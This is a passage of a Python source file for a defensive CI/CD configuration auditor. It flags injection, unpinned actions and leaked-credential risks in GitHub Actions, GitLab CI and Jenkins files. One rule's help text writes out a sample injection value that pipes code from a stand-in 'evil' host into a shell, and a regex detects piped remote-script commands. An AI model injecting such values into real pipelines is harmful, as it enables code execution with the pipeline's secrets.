#!/usr/bin/env python3
"""cnapp_pipeline_audit.py — CI/CD pipeline configuration auditor (AccuKnox parity P1.7).

Static analysis of the files that decide what a pipeline runs, with whose credentials,
on whose machine: GitHub Actions workflows and composite actions, GitLab CI, and
Jenkinsfiles. A pipeline is the most privileged automation most organisations own —
it holds cloud credentials, signs releases and pushes to production — and its
configuration is attack surface in its own right.

WHAT IT LOOKS FOR
-----------------
GitHub Actions (``GHA-``)
  01 ``pull_request_target`` that checks out the pull request's head ("pwn request")
  02 an untrusted ``${{ github.event.* }}`` value expanded inside a ``run:`` script
  03 a third-party action or reusable workflow not pinned to a full commit SHA
  04 a GITHUB_TOKEN with write scopes where untrusted input can reach it, or ``write-all``
  05 no ``permissions:`` anywhere (the token falls back to a default the file cannot show)
  06 a self-hosted runner on a pull-request trigger
  07 ``workflow_run`` that downloads the triggering run's artifacts (artifact poisoning)
  08 ``ACTIONS_ALLOW_UNSECURE_COMMANDS`` switched on
  09 a remote script piped into a shell
  10 a checkout that keeps its credentials while the workspace is uploaded as an artifact
GitLab CI (``GL-``)
  01 a remote include without ``integrity`` or a project include not pinned to a SHA
  02 a job image without a digest (``:latest`` or no tag is worse)
  03 a remote script piped into a shell
  04 ``CI_DEBUG_TRACE`` switched on (prints every variable, masked or not, to the job log)
Jenkins (``JK-``)
  01 Groovy string interpolation of a credential or an untrusted value into ``sh``/``bat``
  02 a shared library loaded without a version
  03 a remote script piped into a shell

HONESTY RULES
-------------
* A file that cannot be parsed is a COVERAGE GAP, reported as such — never a clean file.
* Where a fact cannot be read from the file (the repository's default token permissions,
  whether a tag has been moved), the finding says "not established" instead of guessing
  either way.
* No network: it reads the checkout. No secrets are read or printed.

Standalone on purpose: stdlib + PyYAML (imported lazily), and no ``engine.`` import, so a
CI runner can execute this one file from a checkout of the MonitorCloud repository
(``.github/actions/overwatch-pipeline-audit`` does exactly that). Without PyYAML the YAML
formats are reported as gaps and the CLI exits 2; Jenkinsfiles are read without it.

CLI::

    python -m engine.cnapp_pipeline_audit <repo-dir> [--sarif FILE] [--json FILE]
                                         [--fail-on CRITICAL|HIGH|MEDIUM|LOW]

Exit codes: 0 nothing at or above ``--fail-on``; 1 findings at or above it; 2 the audit
was incomplete (a gap) — an incomplete evaluation is never reported as a pass (D5).
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import sys
from dataclasses import asdict, dataclass, field
from typing import Dict, Iterable, List, Optional, Sequence, Tuple

TOOL_NAME = "overwatch-pipeline-audit"
TOOL_VERSION = "1.0.0"
SEVERITIES = ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO")
_SEV_RANK = {s: i for i, s in enumerate(reversed(SEVERITIES), 1)}     # INFO=1 .. CRITICAL=5

MAX_FILES = 2000
MAX_BYTES = 1_000_000
_SKIP_DIRS = {".git", "node_modules", "vendor", ".venv", "venv", "__pycache__", "dist",
              "build", ".terraform"}

# ═══════════════════════════════════════════════════════════════════════════════
#  Rules
# ═══════════════════════════════════════════════════════════════════════════════
RULES: Dict[str, dict] = {
    "GHA-01": dict(severity="CRITICAL", cwe="CWE-829", name="pull_request_target checks out untrusted code",
                   help="A pull_request_target workflow runs with the BASE repository's secrets and a "
                        "write token. Checking out the pull request's head and then building or "
                        "running anything from it hands both to whoever opened the pull request.",
                   fix="Use the pull_request trigger for anything that runs PR code; if a privileged "
                       "step is needed, split it into a workflow_run job that never executes the "
                       "PR's files."),
    "GHA-02": dict(severity="HIGH", cwe="CWE-78", name="Untrusted input expanded into a script",
                   help="${{ }} is substituted into the script text BEFORE the shell runs, so a pull "
                        "request title, issue body, branch name or commit message containing "
                        "`\"; curl evil | sh; #` becomes code.",
                   fix="Pass the value through an environment variable (env: TITLE: ${{ ... }}) and "
                       "reference \"$TITLE\" quoted in the script."),
    "GHA-03": dict(severity="MEDIUM", cwe="CWE-829", name="Action not pinned to a commit SHA",
                   help="A tag or branch can be moved by the action's owner (or by whoever compromises "
                        "them), and the next run executes the new code with this workflow's secrets.",
                   fix="Pin to the full 40-character commit SHA, keeping the tag in a trailing comment."),
    "GHA-04": dict(severity="HIGH", cwe="CWE-250", name="Write-scoped token where untrusted input reaches",
                   help="A token with write scopes in a workflow that untrusted events trigger "
                        "(pull_request_target, workflow_run, issue_comment, …) turns any injection "
                        "into a push to the repository or a release.",
                   fix="Declare the narrowest permissions: at the workflow level (contents: read) and "
                       "grant writes only to the one job that needs them."),
    "GHA-05": dict(severity="MEDIUM", cwe="CWE-276", name="Token permissions not declared",
                   help="With no permissions: block the GITHUB_TOKEN gets the repository or "
                        "organisation default, which may be read-write and which this file cannot "
                        "show. Not established — declare it.",
                   fix="Add `permissions: contents: read` at the top of the workflow."),
    "GHA-06": dict(severity="HIGH", cwe="CWE-269", name="Self-hosted runner on a pull-request trigger",
                   help="Pull-request code runs on a persistent machine inside your network; a fork "
                        "can leave a backdoor for the next job or read what the previous one left.",
                   fix="Run pull-request jobs on GitHub-hosted or ephemeral runners only."),
    "GHA-07": dict(severity="HIGH", cwe="CWE-494", name="workflow_run consumes the triggering run's artifacts",
                   help="The triggering run may have been a fork's pull request; its artifacts are "
                        "attacker-controlled, and this workflow runs with secrets.",
                   fix="Treat downloaded artifacts as untrusted data: never execute, source or "
                       "unpack them into the workspace before validating them."),
    "GHA-08": dict(severity="HIGH", cwe="CWE-94", name="ACTIONS_ALLOW_UNSECURE_COMMANDS enabled",
                   help="Re-enables the deprecated set-env/add-path workflow commands, which any "
                        "line of untrusted output can use to inject environment variables or PATH.",
                   fix="Remove the variable; use $GITHUB_ENV and $GITHUB_PATH files."),
    "GHA-09": dict(severity="MEDIUM", cwe="CWE-494", name="Remote script piped into a shell",
                   help="Whatever the URL serves at run time executes with the job's credentials; "
                        "nothing pins or verifies it.",
                   fix="Download a pinned version, verify its checksum, then run it."),
    "GHA-10": dict(severity="MEDIUM", cwe="CWE-522", name="Checkout credentials uploaded as an artifact",
                   help="actions/checkout writes the token into .git/config unless persist-credentials "
                        "is false; uploading the workspace uploads the token with it.",
                   fix="Set persist-credentials: false on the checkout, or upload only build outputs."),
    "GL-01": dict(severity="MEDIUM", cwe="CWE-829", name="Pipeline include not pinned",
                  help="A remote include without integrity, or a project include on a branch or tag, "
                       "runs whatever that file says at pipeline time.",
                  fix="Pin project includes to a commit SHA (ref:) and give remote includes an "
                      "integrity: sha256 hash."),
    "GL-02": dict(severity="LOW", cwe="CWE-829", name="Job image not pinned by digest",
                  help="A tag can be re-pushed; the job runs whatever the registry serves today.",
                  fix="Reference the image by digest (image: name@sha256:...)."),
    "GL-03": dict(severity="MEDIUM", cwe="CWE-494", name="Remote script piped into a shell",
                  help="Whatever the URL serves at run time executes with the job's credentials.",
                  fix="Download a pinned version, verify its checksum, then run it."),
    "GL-04": dict(severity="HIGH", cwe="CWE-532", name="CI_DEBUG_TRACE enabled",
                  help="Debug tracing prints every CI/CD variable to the job log, masked variables "
                       "included, where anyone who can read the job can read the secrets.",
                  fix="Remove CI_DEBUG_TRACE from the pipeline; enable it only on a protected branch "
                      "for one run, then rotate the secrets it printed."),
    "JK-01": dict(severity="HIGH", cwe="CWE-78", name="Groovy interpolation into a shell step",
                  help="A double-quoted sh/bat string is interpolated by Groovy before the shell sees "
                       "it: a credential lands in the process list and the build log, and a "
                       "parameter or branch name becomes code.",
                  fix="Use single quotes and let the shell expand the variable: sh 'echo \"$TOKEN\"'."),
    "JK-02": dict(severity="MEDIUM", cwe="CWE-829", name="Shared library loaded without a version",
                  help="@Library without @version loads the library's default branch, so a push to it "
                       "changes every pipeline that uses it.",
                  fix="Load an explicit version: @Library('lib@<tag-or-sha>')."),
    "JK-03": dict(severity="MEDIUM", cwe="CWE-494", name="Remote script piped into a shell",
                  help="Whatever the URL serves at run time executes with the job's credentials.",
                  fix="Download a pinned version, verify its checksum, then run it."),
}


@dataclass(frozen=True)
class PipelineFinding:
    rule_id: str
    severity: str
    file: str                 # repo-relative, forward slashes
    line: int
    message: str
    job: str = ""
    evidence: str = ""        # the offending text, trimmed; never a secret value

    @property
    def cwe(self) -> str:
        return RULES[self.rule_id]["cwe"]


@dataclass(frozen=True)
class CoverageGap:
    file: str
    reason: str


@dataclass
class AuditResult:
    findings: List[PipelineFinding] = field(default_factory=list)
    files_scanned: List[str] = field(default_factory=list)
    gaps: List[CoverageGap] = field(default_factory=list)

    @property
    def complete(self) -> bool:
        return not self.gaps


def _finding(rule_id: str, path: str, line: int, message: str, *, job: str = "",
             evidence: str = "", severity: str = "") -> PipelineFinding:
    return PipelineFinding(rule_id=rule_id, severity=severity or RULES[rule_id]["severity"],
                           file=path, line=max(1, int(line or 1)), message=message, job=job,
                           evidence=" ".join(str(evidence or "").split())[:300])


# ═══════════════════════════════════════════════════════════════════════════════
#  YAML as NODES — exact line numbers, and `on:` stays the string "on"
# ═══════════════════════════════════════════════════════════════════════════════
class YamlUnavailable(RuntimeError):
    pass


def _compose(text: str):
    try:
        import yaml
    except ImportError as e:                          # pragma: no cover - env dependent
        raise YamlUnavailable("PyYAML is not installed") from e
    return yaml.compose(text, Loader=yaml.SafeLoader)


def _is_map(n) -> bool:
    return n is not None and type(n).__name__ == "MappingNode"


def _is_seq(n) -> bool:
    return n is not None and type(n).__name__ == "SequenceNode"


def _is_scalar(n) -> bool:
    return n is not None and type(n).__name__ == "ScalarNode"


def _line(n) -> int:
    return (n.start_mark.line + 1) if n is not None else 1


def _items(n) -> List[Tuple[str, object]]:
    if not _is_map(n):
        return []
    return [(str(k.value) if _is_scalar(k) else "", v) for k, v in n.value]


def _get(n, key: str):
    for k, v in _items(n):
        if k == key:
            return v
    return None


def _seq(n) -> list:
    return list(n.value) if _is_seq(n) else []


def _s(n) -> str:
    return str(n.value) if _is_scalar(n) else ""


def _truthy(n) -> bool:
    return _s(n).strip().lower() in ("true", "yes", "on", "1")


# ═══════════════════════════════════════════════════════════════════════════════
#  GitHub Actions
# ═══════════════════════════════════════════════════════════════════════════════
_EXPR = re.compile(r"\$\{\{(.*?)\}\}", re.S)
#: Contexts an outside contributor controls (GitHub's own "untrusted input" list, plus
#: workflow_run's copies of the same fields and whole-object toJSON dumps).
_UNTRUSTED = re.compile(
    r"github\.head_ref\b"
    r"|github\.event\.(?:issue|pull_request|discussion)\.(?:title|body)\b"
    r"|github\.event\.(?:comment|review|review_comment|discussion_comment)\.body\b"
    r"|github\.event\.pages(?:\[[^\]]*\]|\.\*)?\.page_name\b"
    r"|github\.event\.(?:commits(?:\[[^\]]*\]|\.\*)?|head_commit)\.(?:message|author\.(?:name|email)|committer\.(?:name|email))\b"
    r"|github\.event\.pull_request\.head\.(?:ref|label|repo\.default_branch)\b"
    r"|github\.event\.workflow_run\.(?:head_branch|display_title|head_commit\.(?:message|author\.(?:name|email)))\b"
    r"|toJSON\(\s*github\.event(?:\.(?:issue|pull_request|comment|review|review_comment|discussion|head_commit|commits|workflow_run))?\s*\)",
    re.I)
#: Triggers through which an outsider can start the workflow or feed it input.
_UNTRUSTED_TRIGGERS = ("pull_request_target", "workflow_run", "issue_comment", "issues",
                       "discussion", "discussion_comment", "pull_request_review",
                       "pull_request_review_comment")
_PR_TRIGGERS = ("pull_request", "pull_request_target")
_SHA40 = re.compile(r"^[0-9a-f]{40}$")
_FIRST_PARTY = ("actions", "github")
_PIPE_SHELL = re.compile(
    r"(?:curl|wget)\b[^\n|;]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:ba|z|da|k)?sh\b"
    r"|(?:ba|z)?sh\s+<\(\s*(?:curl|wget)\b"
    r"|(?:iwr|invoke-webrequest)\b[^\n|]*\|\s*iex\b", re.I)
_CHECKOUT_HEAD = re.compile(
    r"github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/"
    r"|github\.event\.workflow_run\.head_(?:sha|branch)", re.I)
_WRITE_SCOPES = ("actions", "checks", "contents", "deployments", "id-token", "issues",
                 "packages", "pages", "pull-requests", "repository-projects",
                 "security-events", "statuses", "attestations")


def _triggers(doc) -> List[str]:
    on = _get(doc, "on")
    if on is None:
        on = _get(doc, "true")             # a document composed by a YAML 1.1 dumper
    if _is_scalar(on):
        return [_s(on)]
    if _is_seq(on):
        return [_s(x) for x in _seq(on)]
    return [k for k, _v in _items(on)]


def _perm_writes(perm) -> Tuple[bool, List[str]]:
    """(write_all, [scopes granted write]) for a permissions node."""
    if _is_scalar(perm):
        return _s(perm).strip() == "write-all", []
    return False, [k for k, v in _items(perm) if _s(v).strip() == "write"]


def _uses_pinned(ref: str) -> Tuple[bool, str]:
    """(pinned, owner) for a `uses:` value. Local actions are always pinned."""
    if ref.startswith("./"):
        return True, ""
    if ref.startswith("docker://"):
        return "@sha256:" in ref, ""
    if "@" not in ref:
        return False, ref.split("/", 1)[0].lower()
    target, version = ref.rsplit("@", 1)
    return bool(_SHA40.match(version.strip())), target.split("/", 1)[0].lower()


def _expressions(text: str) -> List[str]:
    return [m.group(1) for m in _EXPR.finditer(text or "")]


def _injection(text: str) -> Optional[str]:
    for expr in _expressions(text):
        m = _UNTRUSTED.search(expr)
        if m:
            return m.group(0)
    return None


def _scan_steps(path: str, steps, *, job: str, triggers: Sequence[str],
                out: List[PipelineFinding]) -> None:
    pr_target = "pull_request_target" in triggers
    checkout_keeps_creds = False
    for st in _seq(steps):
        uses = _s(_get(st, "uses")).strip()
        with_ = _get(st, "with")
        run = _get(st, "run")
        if uses:
            pinned, owner = _uses_pinned(uses)
            if not pinned:
                first = owner in _FIRST_PARTY
                out.append(_finding(
                    "GHA-03", path, _line(_get(st, "uses")),
                    f"`{uses}` is not pinned to a commit SHA"
                    + (" (GitHub-owned action; lower risk, still mutable)" if first else ""),
                    job=job, evidence=uses, severity="LOW" if first else ""))
            name = uses.split("@", 1)[0].lower()
            if name == "actions/checkout":
                ref = _s(_get(with_, "ref")) + " " + _s(_get(with_, "repository"))
                if pr_target and _CHECKOUT_HEAD.search(ref):
                    out.append(_finding(
                        "GHA-01", path, _line(st),
                        "pull_request_target checks out the pull request's head; every later "
                        "step runs attacker code with this repository's secrets and token",
                        job=job, evidence=ref.strip()))
                if _s(_get(with_, "persist-credentials")).strip().lower() != "false":
                    checkout_keeps_creds = True
            if name in ("actions/download-artifact", "dawidd6/action-download-artifact") \
                    and "workflow_run" in triggers:
                cross = (_get(with_, "run-id") is not None or _get(with_, "run_id") is not None
                         or name.startswith("dawidd6/"))
                if cross:
                    out.append(_finding(
                        "GHA-07", path, _line(st),
                        "artifacts of the triggering run are downloaded; that run may have "
                        "been a fork's pull request", job=job, evidence=uses))
            if name == "actions/upload-artifact" and checkout_keeps_creds:
                p = _s(_get(with_, "path")).strip()
                if p in (".", "./", "*", "**", "${{ github.workspace }}", ".git", ".git/"):
                    out.append(_finding(
                        "GHA-10", path, _line(st),
                        f"the workspace ({p}) is uploaded after a checkout that kept its "
                        "credentials in .git/config", job=job, evidence=p))
            if name == "actions/github-script":
                hit = _injection(_s(_get(with_, "script")))
                if hit:
                    out.append(_finding("GHA-02", path, _line(_get(with_, "script")),
                                        f"`{hit}` is expanded into a github-script body",
                                        job=job, evidence=hit))
        if run is not None:
            text = _s(run)
            hit = _injection(text)
            if hit:
                out.append(_finding("GHA-02", path, _line(run),
                                    f"`{hit}` is expanded into a run: script", job=job,
                                    evidence=hit))
            if _PIPE_SHELL.search(text):
                out.append(_finding("GHA-09", path, _line(run),
                                    "a downloaded script is piped straight into a shell",
                                    job=job, evidence=_PIPE_SHELL.search(text).group(0)))
        _check_env(path, _get(st, "env"), job, out)


def _check_env(path: str, env, job: str, out: List[PipelineFinding]) -> None:
    for k, v in _items(env):
        if k == "ACTIONS_ALLOW_UNSECURE_COMMANDS" and _truthy(v):
            out.append(_finding("GHA-08", path, _line(v),
                                "ACTIONS_ALLOW_UNSECURE_COMMANDS is set to true", job=job,
                                evidence=f"{k}: {_s(v)}"))


def audit_github_workflow(text: str, path: str) -> List[PipelineFinding]:
    """PURE. Findings for one workflow file. Raises ``ValueError`` for an unparseable or
    non-workflow document (the caller records a coverage gap)."""
    doc = _compose(text)
    if not _is_map(doc) or _get(doc, "jobs") is None:
        raise ValueError("not a workflow (no jobs:)")
    out: List[PipelineFinding] = []
    triggers = _triggers(doc)
    untrusted = [t for t in triggers if t in _UNTRUSTED_TRIGGERS]
    top_perm = _get(doc, "permissions")
    _check_env(path, _get(doc, "env"), "", out)

    def judge_perm(perm, where: str, job: str) -> None:
        write_all, writes = _perm_writes(perm)
        if write_all:
            out.append(_finding("GHA-04", path, _line(perm),
                                f"{where} grants permissions: write-all", job=job,
                                evidence="write-all"))
        elif untrusted and writes:
            out.append(_finding(
                "GHA-04", path, _line(perm),
                f"{where} grants write ({', '.join(sorted(writes))}) in a workflow triggered "
                f"by {', '.join(untrusted)}", job=job, evidence=", ".join(sorted(writes))))

    if top_perm is not None:
        judge_perm(top_perm, "the workflow", "")
    any_job_perm = False
    for job, body in _items(_get(doc, "jobs")):
        perm = _get(body, "permissions")
        if perm is not None:
            any_job_perm = True
            judge_perm(perm, f"job {job}", job)
        uses = _s(_get(body, "uses")).strip()           # reusable workflow call
        if uses:
            pinned, owner = _uses_pinned(uses)
            if not pinned:
                out.append(_finding("GHA-03", path, _line(_get(body, "uses")),
                                    f"reusable workflow `{uses}` is not pinned to a commit SHA",
                                    job=job, evidence=uses,
                                    severity="LOW" if owner in _FIRST_PARTY else ""))
        runs_on = _get(body, "runs-on")
        labels = ([_s(x) for x in _seq(runs_on)] if _is_seq(runs_on)
                  else [_s(_get(runs_on, "group")), *(_s(x) for x in _seq(_get(runs_on, "labels")))]
                  if _is_map(runs_on) else [_s(runs_on)])
        if any(lbl.strip().lower() == "self-hosted" for lbl in labels) \
                and any(t in _PR_TRIGGERS for t in triggers):
            out.append(_finding("GHA-06", path, _line(runs_on),
                                f"job {job} runs on a self-hosted runner and the workflow runs "
                                f"on {', '.join(t for t in triggers if t in _PR_TRIGGERS)}",
                                job=job, evidence="self-hosted"))
        _check_env(path, _get(body, "env"), job, out)
        _scan_steps(path, _get(body, "steps"), job=job, triggers=triggers, out=out)
    if top_perm is None and not any_job_perm:
        out.append(_finding("GHA-05", path, _line(_get(doc, "jobs")),
                            "no permissions: block; the token gets the repository or "
                            "organisation default, which this file cannot show (not established)"))
    return out


def audit_github_action(text: str, path: str) -> List[PipelineFinding]:
    """PURE. A composite action's steps carry the same injection and pinning risks."""
    doc = _compose(text)
    runs = _get(doc, "runs")
    if not _is_map(doc) or runs is None:
        raise ValueError("not an action (no runs:)")
    out: List[PipelineFinding] = []
    if _s(_get(runs, "using")).strip() == "composite":
        _scan_steps(path, _get(runs, "steps"), job="(composite action)", triggers=[], out=out)
    return out


# ═══════════════════════════════════════════════════════════════════════════════
#  GitLab CI
# ═══════════════════════════════════════════════════════════════════════════════
_GL_KEYWORDS = {"stages", "variables", "default", "include", "workflow", "image", "services",
                "before_script", "after_script", "cache", "pages"}


def _gl_image(path: str, node, job: str, out: List[PipelineFinding]) -> None:
    name = _s(_get(node, "name")) if _is_map(node) else _s(node)
    name = name.strip()
    if not name or "@sha256:" in name or name.startswith("$"):
        return
    last = name.rsplit("/", 1)[-1]
    tag = last.split(":", 1)[1] if ":" in last else ""
    worse = tag in ("", "latest")
    out.append(_finding("GL-02", path, _line(node),
                        f"image `{name}` is " + ("unpinned (no tag or :latest)" if worse
                                                 else "pinned by tag, not digest"),
                        job=job, evidence=name, severity="MEDIUM" if worse else ""))


def _gl_scripts(path: str, body, job: str, out: List[PipelineFinding]) -> None:
    for key in ("before_script", "script", "after_script"):
        node = _get(body, key)
        lines = _seq(node) if _is_seq(node) else ([node] if _is_scalar(node) else [])
        for ln in lines:
            text = _s(ln)
            m = _PIPE_SHELL.search(text)
            if m:
                out.append(_finding("GL-03", path, _line(ln),
                                    "a downloaded script is piped straight into a shell",
                                    job=job, evidence=m.group(0)))


def _gl_variables(path: str, node, job: str, out: List[PipelineFinding]) -> None:
    for k, v in _items(node):
        val = _get(v, "value") if _is_map(v) else v
        if k == "CI_DEBUG_TRACE" and _truthy(val):
            out.append(_finding("GL-04", path, _line(v), "CI_DEBUG_TRACE is set to true",
                                job=job, evidence=f"{k}: {_s(val)}"))


def audit_gitlab_ci(text: str, path: str) -> List[PipelineFinding]:
    """PURE. Findings for one GitLab CI file (local includes are files of their own)."""
    doc = _compose(text)
    if not _is_map(doc):
        raise ValueError("not a GitLab CI document")
    out: List[PipelineFinding] = []
    inc = _get(doc, "include")
    for entry in (_seq(inc) if _is_seq(inc) else [inc] if inc is not None else []):
        if _is_scalar(entry):
            v = _s(entry)
            if v.startswith(("http://", "https://")):
                out.append(_finding("GL-01", path, _line(entry),
                                    f"remote include `{v}` has no integrity hash", evidence=v))
            continue
        remote, project = _s(_get(entry, "remote")), _s(_get(entry, "project"))
        if remote and _get(entry, "integrity") is None:
            out.append(_finding("GL-01", path, _line(entry),
                                f"remote include `{remote}` has no integrity hash",
                                evidence=remote))
        if project:
            ref = _s(_get(entry, "ref")).strip()
            if not _SHA40.match(ref):
                out.append(_finding(
                    "GL-01", path, _line(entry),
                    f"project include `{project}` is on "
                    + (f"ref `{ref}`, a branch or tag that can move" if ref
                       else "the project's default branch"), evidence=f"{project}@{ref or 'HEAD'}"))
    _gl_variables(path, _get(doc, "variables"), "", out)
    default = _get(doc, "default")
    if _get(doc, "image") is not None:
        _gl_image(path, _get(doc, "image"), "", out)
    if _get(default, "image") is not None:
        _gl_image(path, _get(default, "image"), "default", out)
    for job, body in _items(doc):
        if job in _GL_KEYWORDS or job.startswith(".") or not _is_map(body):
            continue
        if _get(body, "image") is not None:
            _gl_image(path, _get(body, "image"), job, out)
        _gl_variables(path, _get(body, "variables"), job, out)
        _gl_scripts(path, body, job, out)
    for job, body in _items(doc):              # hidden templates (.name:) carry scripts too
        if job.startswith(".") and _is_map(body):
            _gl_scripts(path, body, job, out)
    return out


# ═══════════════════════════════════════════════════════════════════════════════
#  Jenkins (Groovy; read as text — no YAML)
# ═══════════════════════════════════════════════════════════════════════════════
_JK_SHELL = re.compile(
    r"\b(sh|bat|powershell|pwsh)\s*\(?\s*(?:script\s*:\s*)?(\"\"\"|\")(.*?)(?<!\\)\2", re.S)
#: ``\$NAME`` is escaped from Groovy and expanded by the shell — the SAFE form — so the
#: backslash is excluded; ``${name}`` and ``$name`` are Groovy GString interpolation.
_JK_INTERP = re.compile(r"(?<!\\)\$\{\s*([A-Za-z_][\w.]*)\s*\}|(?<!\\)\$([A-Za-z_]\w*)")
_JK_CRED_VARS = re.compile(
    r"\b(?:variable|usernameVariable|passwordVariable|keyFileVariable|passphraseVariable|"
    r"tokenVariable)\s*:\s*['\"]([A-Za-z_]\w*)['\"]")
_JK_UNTRUSTED = re.compile(r"^(?:params\.|env\.(?:CHANGE_|BRANCH_NAME|TAG_NAME|GIT_BRANCH))")
_JK_LIBRARY = re.compile(r"@Library\s*\(\s*(\[[^\]]*\]|['\"][^'\"]*['\"])")


def _lineno(text: str, pos: int) -> int:
    return text.count("\n", 0, pos) + 1


def audit_jenkinsfile(text: str, path: str) -> List[PipelineFinding]:
    """PURE. Regex-level, deliberately conservative: it flags interpolation of names it
    can SEE are credentials or untrusted (withCredentials variables, params., change and
    branch names), not every ${} in a double-quoted string."""
    out: List[PipelineFinding] = []
    creds = set(_JK_CRED_VARS.findall(text))
    for m in _JK_SHELL.finditer(text):
        body = m.group(3)
        for im in _JK_INTERP.finditer(body):
            name = im.group(1) or im.group(2)
            bare = name.split(".", 1)[-1] if name.startswith("env.") else name
            if name in creds or bare in creds:
                why = "a credential"
            elif _JK_UNTRUSTED.match(name):
                why = "an untrusted value"
            else:
                continue
            out.append(_finding("JK-01", path, _lineno(text, m.start()),
                                f"{why} (`{name}`) is interpolated by Groovy into a "
                                f"{m.group(1)} step", evidence=f"{m.group(1)} \"…${{{name}}}…\""))
            break
        pm = _PIPE_SHELL.search(body)
        if pm:
            out.append(_finding("JK-03", path, _lineno(text, m.start()),
                                "a downloaded script is piped straight into a shell",
                                evidence=pm.group(0)))
    for m in _JK_LIBRARY.finditer(text):
        for lib in re.findall(r"['\"]([^'\"]+)['\"]", m.group(1)):
            if "@" not in lib:
                out.append(_finding("JK-02", path, _lineno(text, m.start()),
                                    f"shared library `{lib}` is loaded without a version",
                                    evidence=lib))
    return out


# ═══════════════════════════════════════════════════════════════════════════════
#  Discovery + orchestration
# ═══════════════════════════════════════════════════════════════════════════════
def classify(rel: str) -> Optional[str]:
    """'gha-workflow' | 'gha-action' | 'gitlab' | 'jenkins' | None for a repo-relative path."""
    r = rel.replace("\\", "/")
    base = r.rsplit("/", 1)[-1]
    low = base.lower()
    if r.startswith(".github/workflows/") and low.endswith((".yml", ".yaml")):
        return "gha-workflow"
    if low in ("action.yml", "action.yaml") and (r.startswith(".github/") or "/" not in r):
        return "gha-action"
    if low == ".gitlab-ci.yml" or (low.endswith(".gitlab-ci.yml")
                                   and (r.startswith(".gitlab/") or r.startswith("ci/"))):
        return "gitlab"
    if base == "Jenkinsfile" or base.startswith("Jenkinsfile.") or low.endswith(".jenkinsfile"):
        return "jenkins"
    return None


_AUDITORS = {"gha-workflow": audit_github_workflow, "gha-action": audit_github_action,
             "gitlab": audit_gitlab_ci, "jenkins": audit_jenkinsfile}


def discover(root: str) -> Tuple[List[Tuple[str, str]], List[CoverageGap]]:
    found: List[Tuple[str, str]] = []
    gaps: List[CoverageGap] = []
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = sorted(d for d in dirnames if d not in _SKIP_DIRS
                             and not (d.startswith(".") and d not in (".github", ".gitlab")))
        for fn in sorted(filenames):
            rel = os.path.relpath(os.path.join(dirpath, fn), root).replace("\\", "/")
            kind = classify(rel)
            if kind is None:
                continue
            if len(found) >= MAX_FILES:
                gaps.append(CoverageGap(rel, f"file budget of {MAX_FILES} reached; not read"))
                continue
            found.append((kind, rel))
    return found, gaps


def audit_tree(root: str) -> AuditResult:
    """Audit every pipeline file under ``root``. Every file is either scanned or a gap."""
    res = AuditResult()
    files, gaps = discover(root)
    res.gaps.extend(gaps)
    for kind, rel in files:
        full = os.path.join(root, rel)
        try:
            if os.path.getsize(full) > MAX_BYTES:
                res.gaps.append(CoverageGap(rel, f"larger than {MAX_BYTES} bytes; not read"))
                continue
            with open(full, encoding="utf-8") as fh:
                text = fh.read()
        except (OSError, UnicodeDecodeError) as e:
            res.gaps.append(CoverageGap(rel, f"unreadable: {type(e).__name__}"))
            continue
        try:
            res.findings.extend(_AUDITORS[kind](text, rel))
            res.files_scanned.append(rel)
        except YamlUnavailable as e:
            res.gaps.append(CoverageGap(rel, str(e)))
        except Exception as e:                        # noqa: BLE001 - a gap, never a crash
            res.gaps.append(CoverageGap(rel, f"not parsed: {type(e).__name__}: {e}"[:200]))
    res.findings.sort(key=lambda f: (-_SEV_RANK.get(f.severity, 0), f.file, f.line, f.rule_id))
    return res


# ═══════════════════════════════════════════════════════════════════════════════
#  Output: SARIF 2.1.0 (ingested by the hub's SAST lane) and JSON
# ═══════════════════════════════════════════════════════════════════════════════
_SARIF_LEVEL = {"CRITICAL": "error", "HIGH": "error", "MEDIUM": "warning", "LOW": "note",
                "INFO": "note"}
_SECURITY_SEVERITY = {"CRITICAL": "9.5", "HIGH": "8.0", "MEDIUM": "5.5", "LOW": "3.0",
                      "INFO": "0.0"}


def to_sarif(res: AuditResult) -> dict:
    """PURE. One run; rules carry the CWE as a tag (the hub's SAST lane reads it) and a
    security-severity; incomplete coverage is stated in the invocation, so a consumer
    cannot read a partial audit as a clean one."""
    used = sorted({f.rule_id for f in res.findings})
    rules = [{
        "id": rid, "name": RULES[rid]["name"],
        "shortDescription": {"text": RULES[rid]["name"]},
        "fullDescription": {"text": RULES[rid]["help"]},
        "help": {"text": RULES[rid]["fix"]},
        "properties": {"tags": ["security", "ci-cd", f"external/cwe/{RULES[rid]['cwe'].lower()}"],
                       "security-severity": _SECURITY_SEVERITY[RULES[rid]["severity"]]},
    } for rid in used]
    results = []
    for f in res.findings:
        fp = hashlib.sha256(f"{f.rule_id}|{f.file}|{f.job}|{f.evidence}".encode()).hexdigest()
        results.append({
            "ruleId": f.rule_id, "level": _SARIF_LEVEL[f.severity],
            "message": {"text": f.message},
            "locations": [{"physicalLocation": {"artifactLocation": {"uri": f.file},
                                                "region": {"startLine": f.line}}}],
            "partialFingerprints": {"overwatchPipeline/v1": fp[:32]},
            "properties": {"severity": f.severity, "security-severity":
                           _SECURITY_SEVERITY[f.severity], "job": f.job},
        })
    notes = [{"level": "warning", "message": {"text": f"NOT EVALUATED {g.file}: {g.reason}"}}
             for g in res.gaps]
    return {
        "version": "2.1.0",
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "runs": [{
            "tool": {"driver": {"name": TOOL_NAME, "version": TOOL_VERSION, "rules": rules}},
            "invocations": [{"executionSuccessful": res.complete,
                             "toolExecutionNotifications": notes}],
            "results": results,
            "properties": {"overwatch": {"files_scanned": len(res.files_scanned),
                                         "gaps": len(res.gaps), "complete": res.complete}},
        }],
    }


def to_json(res: AuditResult) -> dict:
    return {"tool": TOOL_NAME, "version": TOOL_VERSION, "complete": res.complete,
            "files_scanned": res.files_scanned,
            "gaps": [asdict(g) for g in res.gaps],
            "findings": [{**asdict(f), "cwe": f.cwe, "name": RULES[f.rule_id]["name"],
                          "fix": RULES[f.rule_id]["fix"]} for f in res.findings]}


def exit_code(res: AuditResult, fail_on: str = "HIGH") -> int:
    """0 clean at the threshold, 1 a finding at or above it, 2 incomplete (D5: an
    incomplete evaluation is never a pass, even when what was read is clean)."""
    floor = _SEV_RANK.get((fail_on or "HIGH").upper(), _SEV_RANK["HIGH"])
    if any(_SEV_RANK.get(f.severity, 0) >= floor for f in res.findings):
        return 1
